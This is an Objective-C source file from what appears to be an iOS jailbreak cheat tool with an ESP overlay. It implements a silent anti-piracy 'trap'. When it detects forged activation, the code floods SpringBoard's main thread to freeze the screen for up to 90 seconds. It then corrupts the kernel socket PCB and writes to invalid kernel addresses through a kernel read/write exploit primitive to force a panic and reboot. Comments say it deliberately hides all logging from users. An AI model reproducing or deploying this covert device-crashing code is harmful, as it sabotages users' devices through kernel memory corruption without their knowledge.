//
//  JFTrap.m  ★ v317
//  陷阱实现：武装判定 + 内核级重启
//
//  注意：这里用的是"故意弄坏内核对象"触发 panic，不是调用 panic()。
//  这个链里没有内核函数调用原语（RemoteCall 只到用户态 SpringBoard），
//  所以走"把 krw 用的 socket PCB 写坏，再立刻通过它读写"这条路 —— 内核会在下一次
//  访问该 inpcb 时踩空指针/野指针 → panic → 设备重启。
//  失败再退一步写非法内核地址，最后才 abort()（只杀进程，不算重启）。
//

#import "JFTrap.h"
#import <UIKit/UIKit.h>

// 这个项目里这些是 C 符号（darksword.h）
extern uint64_t ds_get_rw_socket_pcb(void);
extern uint64_t ds_kread64(uint64_t address);
extern void     ds_kwrite64(uint64_t address, uint64_t value);
extern void     ds_kwrite32(uint64_t address, uint32_t value);
extern void     ds_kwrite16(uint64_t addr, uint16_t val);
extern BOOL     ds_is_ready(void);

static BOOL gArmed = NO;
static BOOL gStrong = NO;        // YES = 点一次就干；NO = 先降级
static char gReason[128] = {0};

// ★ v318：默认**完全静默** —— 不给破解的人任何提示（不写 UI 日志、不 NSLog、不落文件）。
//   要排查时自己编一个 -DJF_TRAP_DEBUG 的包。
static void jfTrapLog(const char *fmt, ...) {
#ifndef JF_TRAP_DEBUG
    (void)fmt;
    return;
#endif
    va_list ap; va_start(ap, fmt);
    char buf[512];
    vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    // 落盘：重启之后还能看到到底是不是陷阱触发的
    NSString *dir = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    NSString *path = [dir stringByAppendingPathComponent:@"jf_trap.log"];
    NSString *line = [NSString stringWithFormat:@"%s %s\n",
                      [[NSDate date].description UTF8String] ?: "", buf];
    FILE *f = fopen(path.UTF8String, "a");
    if (f) { fputs(line.UTF8String, f); fflush(f); fsync(fileno(f)); fclose(f); }
}

void jfTrapArmStrong(const char *why) {
    if (gArmed && gStrong) return;
    gArmed = YES; gStrong = YES;
    snprintf(gReason, sizeof(gReason), "%s", why ?: "unknown");
    jfTrapLog("武装(strong)：%s", gReason);
}

void jfTrapArmSoft(const char *why) {
    if (gArmed) return;
    gArmed = YES; gStrong = NO;
    snprintf(gReason, sizeof(gReason), "%s", why ?: "unknown");
    jfTrapLog("武装(soft)：%s", gReason);
}

void jfTrapArm(const char *why) { jfTrapArmStrong(why); }

/// 点「提权」：strong 直接触发；soft 先静默降级一次（看起来就是"授权到期了"）
BOOL jfTrapOnBootTap(void) {
    // ★ 只在"授权是伪造的"这一种情况下动手，环境类信号（越狱/注入/hosts/调试）一律不参与：
    //   否则正常越狱用户点一下就被重启。
    {
        extern BOOL jfBootPermitValid(void);
        extern BOOL jfCardHasToken(void);
        extern BOOL jfTrustedByCloud(void);
        // ① 云端偏移已到齐 + 许可有效 → 完全信任，绝不触发
        if (jfTrustedByCloud()) return NO;
        if (jfBootPermitValid()) return NO;
        // ② 没许可也没 token = 激活状态是本地伪造/patch 出来的
        if (!jfCardHasToken()) jfTrapArmStrong("forged-activation");
    }
    if (!gArmed) return NO;

    if (!gStrong) {
        // 软档：第一次只降级，不重启 —— 正常用户遇到状态损坏也只会被要求重输卡密
        static NSString *const kStageKey = @"jf_card_stage";
        NSUserDefaults *u = [NSUserDefaults standardUserDefaults];
        NSInteger stage = [u integerForKey:kStageKey];
        if (stage <= 0) {
            [u setInteger:1 forKey:kStageKey];
            [u synchronize];
            jfTrapLog("软档：第一次 → 静默降级");
            extern void jfCardDeactivate(void);
            extern void jfLicenseGateShow(void);
            jfCardDeactivate();
            jfLicenseGateShow();
            return YES;
        }
        jfTrapLog("软档：第二次 → 升级为触发");
    }

    jfTrapTrigger();
    return YES;
}

BOOL jfTrapArmed(void) { return gArmed; }
const char *jfTrapReason(void) { return gReason; }

void jfTrapNoteRisk(NSUInteger riskBits) {
    (void)riskBits;   // 环境类风险只在日志/上报里体现，不武装陷阱
}

#pragma mark - 触发

/// ① 把 krw 的 socket PCB 写坏 → 立刻通过它读写 → 内核 UAF/野指针 panic
static BOOL jfTrapKillViaSocket(void) {
    if (!ds_is_ready()) {
        jfTrapLog("krw 没 ready，跳过 socket 这条路");
        return NO;
    }
    uint64_t pcb = ds_get_rw_socket_pcb();
    jfTrapLog("rw socket pcb = 0x%llx", (unsigned long long)pcb);
    if (!pcb) return NO;

    @try {
        // inpcb 里这几处都是后续每次读写都会用到的：写坏 → 下一次运算就是野指针
        ds_kwrite64(pcb + 0x08, 0x4141414141414141ULL);
        ds_kwrite64(pcb + 0x10, 0x4242424242424242ULL);
        ds_kwrite64(pcb + 0x18, 0x4343434343434343ULL);
        ds_kwrite32(pcb + 0x20, 0xDEADBEEFu);
        ds_kwrite16(pcb + 0x24, 0xBEEF);
        jfTrapLog("pcb 已写坏，触发一次读写…");
        // 这一步大概率直接 panic（内核拿着被改坏的 inpcb 去访问）
        (void)ds_kread64(pcb);
        (void)ds_kread64(pcb + 0x08);
    } @catch (NSException *e) {
        jfTrapLog("socket 路异常：%s", e.reason.UTF8String ?: "");
    }
    return NO;   // 正常应该走不到这里
}

/// ② 直接往明显非法的内核地址写
static BOOL jfTrapKillViaBadWrite(void) {
    if (!ds_is_ready()) return NO;
    @try {
        jfTrapLog("往非法内核地址写…");
        ds_kwrite64(0xDEAD000000000000ULL, 0x4141414141414141ULL);
        ds_kwrite64(0xFFFFFFF000000000ULL, 0x4242424242424242ULL);
    } @catch (NSException *e) {
        jfTrapLog("非法写异常：%s", e.reason.UTF8String ?: "");
    }
    return NO;
}

/// ③ 堵死 SpringBoard 主线程：位图模式每帧整屏上传 + 疯狂重建槽位。
///    这是历史上"挂上悬浮球后系统卡死、等很久才重启"的那条路（CA 主线程被 3MB/帧塞满 → watchdog）。
static void jfTrapFreezeSpringBoard(void) {
    jfTrapLog("开始堵 SB 主线程（位图猛冲）");
    Class espCls = NSClassFromString(@"JFESP");
    if (!espCls) return;
    id esp = [espCls performSelector:@selector(shared)];
    if (!esp) return;

    // 开位图模式（整屏 CGImage 提交），然后高频强制重绘 + 重建槽位
    @try { [esp setValue:@(YES) forKey:@"imgMode"]; } @catch (NSException *e) { (void)e; }

    CFAbsoluteTime t0 = CFAbsoluteTimeGetCurrent();
    __block volatile BOOL stop = NO;
    for (int i = 0; i < 100000 && !stop; i++) {
        @autoreleasepool {
            @try {
                [esp performSelector:@selector(reloadViews)];   // 每次 = 一批 SB addSubview/设几何
            } @catch (NSException *e) { (void)e; }
        }
        if ((i & 63) == 0) {
            if (CFAbsoluteTimeGetCurrent() - t0 > 90.0) stop = YES;   // 最多堵 90 秒
        }
    }
    jfTrapLog("位图猛冲结束（%.1fs）", CFAbsoluteTimeGetCurrent() - t0);
}

BOOL jfTrapTrigger(void) {
    jfTrapLog("触发陷阱（原因：%s）", gReason);

    // ① 先卡死：SB 主线程被堵 → 屏幕冻住、触摸无响应 → watchdog 超时 → 注销/重启
    jfTrapFreezeSpringBoard();

    // ② 再补一刀：内核对象写坏（防止 watchdog 只是 respring 回来了）
    if (jfTrapKillViaSocket()) return YES;
    if (jfTrapKillViaBadWrite()) return YES;

    // 走到这里说明内核那条路没成（可能还没起爆 / 权限不够）：
    // 至少把进程弄死，别让对方继续用。
    jfTrapLog("内核路没成，退出进程");
    __builtin_trap();
    return NO;
}
